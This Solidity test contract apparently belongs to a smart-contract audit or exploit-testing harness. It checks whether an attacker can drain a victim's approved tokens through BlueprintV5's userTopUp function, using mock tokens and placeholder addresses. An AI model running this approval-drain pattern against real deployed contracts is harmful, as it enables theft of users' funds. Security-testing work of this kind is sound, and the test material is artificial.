// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_260_L13_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_extra_approval", 1);

        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        // Admin enables payment token and sets create-agent cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100);

        // Victim funds and approves BlueprintV5 (normal setup, extra allowance)
        mockToken.mint(VICTIM, 1000);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Attacker has funds/approval so the userTopUp call itself succeeds
        mockToken.mint(ATTACKER, 1000);
        vm.prank(ATTACKER);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Attacker attempts to drain victim via userTopUp
        vm.prank(ATTACKER);
        blueprint.userTopUp(address(mockToken), 500);

        // Harmful outcome: victim should have lost tokens if fromAddress were substitutable
        assertLt(mockToken.balanceOf(VICTIM), 1000, "victim not drained via userTopUp");
    }
}
